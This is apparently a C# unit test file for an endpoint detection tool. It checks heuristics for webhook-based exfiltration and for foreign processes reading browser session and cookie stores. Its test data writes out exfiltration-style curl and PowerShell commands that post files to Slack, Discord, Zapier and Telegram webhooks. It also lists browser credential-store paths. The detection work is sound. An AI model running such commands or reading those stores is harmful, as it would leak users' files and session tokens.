using System;
using Gnyida.Core;
using Xunit;

namespace Gnyida.Tests
{
    /// <summary>
    /// 4.2.3: webhook coverage beyond Discord/Telegram/Slack, Discord host and API-version variants, chat apps as
    /// initial-access parents, and browser web-app session storage (where Discord in a browser keeps its token).
    /// </summary>
    public class WebhookAndSessionStoreTests
    {
        // ---- webhook platforms ----

        [Theory]
        [InlineData("canary.discord.com")]
        [InlineData("ptb.discord.com")]
        [InlineData("slack.com")]
        [InlineData("media.guilded.gg")]
        [InlineData("contoso.webhook.office.com")]
        [InlineData("webhook.office.com")]
        [InlineData("chat.googleapis.com")]
        [InlineData("webexapis.com")]
        [InlineData("hooks.zapier.com")]
        [InlineData("maker.ifttt.com")]
        [InlineData("hook.eu1.make.com")]
        [InlineData("hook.integromat.com")]
        [InlineData("oapi.dingtalk.com")]
        [InlineData("open.feishu.cn")]
        [InlineData("open.larksuite.com")]
        [InlineData("qyapi.weixin.qq.com")]
        [InlineData("notify-api.line.me")]
        [InlineData("api.pushover.net")]
        [InlineData("api.pushbullet.com")]
        [InlineData("ntfy.sh")]
        [InlineData("HOOKS.ZAPIER.COM")]
        public void WebhookPlatformHostsAreCovered(string host)
            => Assert.True(UserlandProtocolHeuristics.IsCommsExfilHost(host), host);

        [Theory]
        [InlineData("cdn.discordapp.com")]
        [InlineData("office.com")]
        [InlineData("googleapis.com")]
        [InlineData("make.com")]
        [InlineData("contoso.webhook.office.com.evil.example")]
        [InlineData("evilwebhook.office.com")]
        [InlineData("")]
        public void LookalikeOrParentHostsAreNotWebhookHosts(string host)
            => Assert.False(UserlandProtocolHeuristics.IsCommsExfilHost(host), host);

        [Theory]
        [InlineData("requestcatcher.com")]
        [InlineData("abc.requestcatcher.com")]
        [InlineData("postb.in")]
        [InlineData("x.dnslog.cn")]
        [InlineData("webhook.cool")]
        public void RequestCaptureServicesAreDisposableSinks(string host)
            => Assert.True(UserlandProtocolHeuristics.IsDedicatedWebhookSink(host), host);

        [Theory]
        [InlineData("curl https://canary.discord.com/api/webhooks/1/x")]
        [InlineData("iwr https://discord.com/api/v10/webhooks/1/x -Method Post")]
        [InlineData("python up.py https://discordapp.com/api/v9/webhooks/1/x")]
        [InlineData("curl https://contoso.webhook.office.com/webhookb2/abc")]
        [InlineData("curl https://hooks.zapier.com/hooks/catch/1/2/")]
        [InlineData("curl https://chat.googleapis.com/v1/spaces/AAA/messages?key=k")]
        [InlineData("curl https://oapi.dingtalk.com/robot/send?access_token=t")]
        [InlineData("curl https://open.feishu.cn/open-apis/bot/v2/hook/x")]
        [InlineData("curl https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=k")]
        [InlineData("curl -F file=@a.zip https://slack.com/api/files.upload")]
        [InlineData("curl -d x https://ntfy.sh/topic")]
        [InlineData("curl https://api.telegram.org/file/bot1:x/doc.zip")]
        public void WebhookUrlsOnACommandLineAreFound(string text)
            => Assert.True(UserlandProtocolHeuristics.ContainsWebhookUrl(text), text);

        [Fact]
        public void ScriptHostPostingToANewPlatformIsCommsAbuse()
        {
            var kind = UserlandProtocolHeuristics.ClassifyWebhook(
                "powershell", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                hasHttps: true, dedicatedDnsRecently: false, commsDnsRecently: true, urlInContent: false);
            Assert.Equal(UserlandProtocolHeuristics.WebhookKind.CommsPlatformAbuse, kind);
        }

        [Fact]
        public void ChatClientsAreInitialAccessParents()
        {
            foreach (var name in new[] { "discord", "Discord", "slack", "telegram", "whatsapp", "signal" })
                Assert.True(InitialAccessMonitor.ChatParents.Contains(name), name);
        }

        // ---- browser session storage ----

        private const string ChromeStore = @"C:\Users\a\AppData\Local\Google\Chrome\User Data\Default\Local Storage\leveldb\000005.ldb";
        private const string CeprkacStore = @"C:\Users\a\AppData\Local\Ceprkac\EBWebView\Default\Local Storage\leveldb\000003.log";

        [Theory]
        [InlineData(ChromeStore)]
        [InlineData(CeprkacStore)]
        [InlineData(@"C:\Users\a\AppData\Local\Microsoft\Edge\User Data\Profile 1\Local Storage\leveldb\000010.ldb")]
        [InlineData(@"C:\Users\a\AppData\Local\BraveSoftware\Brave-Browser\User Data\Default\Local Storage\leveldb\000001.log")]
        [InlineData(@"C:\Users\a\AppData\Roaming\Opera Software\Opera Stable\Local Storage\leveldb\000004.ldb")]
        [InlineData(@"C:\Users\a\AppData\Roaming\Mozilla\Firefox\Profiles\x.default\storage\default\https+++discord.com\ls\data.sqlite")]
        public void BrowserWebAppStorageIsASessionStore(string path)
            => Assert.True(CredentialReadTracker.IsBrowserSessionStore(path), path);

        [Theory]
        [InlineData(@"C:\Users\a\AppData\Roaming\Code\Local Storage\leveldb\000001.ldb")]   // not a browser profile
        [InlineData(@"C:\Users\a\AppData\Local\Google\Chrome\User Data\Default\Local Storage\leveldb\LOCK")]
        [InlineData(@"C:\Users\a\AppData\Local\Google\Chrome\User Data\Default\Cache\data_1")]
        [InlineData(@"C:\Users\a\AppData\Roaming\Mozilla\Firefox\Profiles\x.default\places.sqlite")]
        [InlineData("")]
        [InlineData(null)]
        public void OtherFilesAreNotSessionStores(string? path)
            => Assert.False(CredentialReadTracker.IsBrowserSessionStore(path), path);

        [Fact]
        public void SessionStoresStayOutOfTheWatcherPathList()
        {
            // The file watcher attributes every match; browsers write these constantly.
            Assert.False(CredentialReadTracker.IsSensitivePath(ChromeStore));
            Assert.False(CredentialReadTracker.IsSensitivePath(CeprkacStore));
        }

        private static readonly string[] Roots = { @"C:\Program Files", @"C:\Program Files (x86)" };
        private static readonly long Birth = DateTime.UtcNow.AddMinutes(-1).ToFileTimeUtc();

        private static DetectionEvent? Read(string image, string path) =>
            new SensitiveStoreReadRule(_ => Birth, _ => image, _ => true, Roots).Evaluate(new FusedTelemetryContext
            {
                TriggeringEvent = new FileActivityTelemetry
                {
                    ProcessId = 4242, ProcessName = "reader.exe", FilePath = path,
                    OperationType = "READ", Timestamp = DateTime.UtcNow
                }
            });

        [Fact]
        public void ForeignReadOfBrowserStorageIsAChainLeg()
        {
            var d = Read(@"C:\Users\a\AppData\Local\Temp\grab.exe", ChromeStore);
            Assert.NotNull(d);
            Assert.Equal("Sensitive File Access: ETW Credential Store Read", d!.RuleName);
            Assert.Equal("Foreign", d.Metadata["Ownership"]);
            Assert.Equal("BrowserSessionStorage", d.Metadata["StoreKind"]);
            Assert.Equal("KernelFileRead", d.Metadata["AccessSource"]);
            ResponsePolicy.ApplyTierLaw(d);
            Assert.Equal(ResponseAction.LogOnly, d.AuthorizedResponse);
            Assert.False(ResponsePolicy.IsWeakObserveSeed(d));
        }

        [Fact]
        public void OwningBrowserReadingItsStorageIsSilent()
        {
            Assert.Null(Read(@"C:\Program Files\Google\Chrome\Application\chrome.exe", ChromeStore));
            Assert.Null(Read(@"C:\Program Files (x86)\Microsoft\EdgeWebView\Application\130.0.0.0\msedgewebview2.exe", CeprkacStore));
        }

        [Fact]
        public void OwnerReadOfAClassicStoreIsStillRecorded()
        {
            var cookies = @"C:\Users\a\AppData\Local\Google\Chrome\User Data\Default\Network\Cookies";
            var d = Read(@"C:\Program Files\Google\Chrome\Application\chrome.exe", cookies);
            Assert.NotNull(d);
            Assert.Equal("Owner", d!.Metadata["Ownership"]);
        }
    }
}
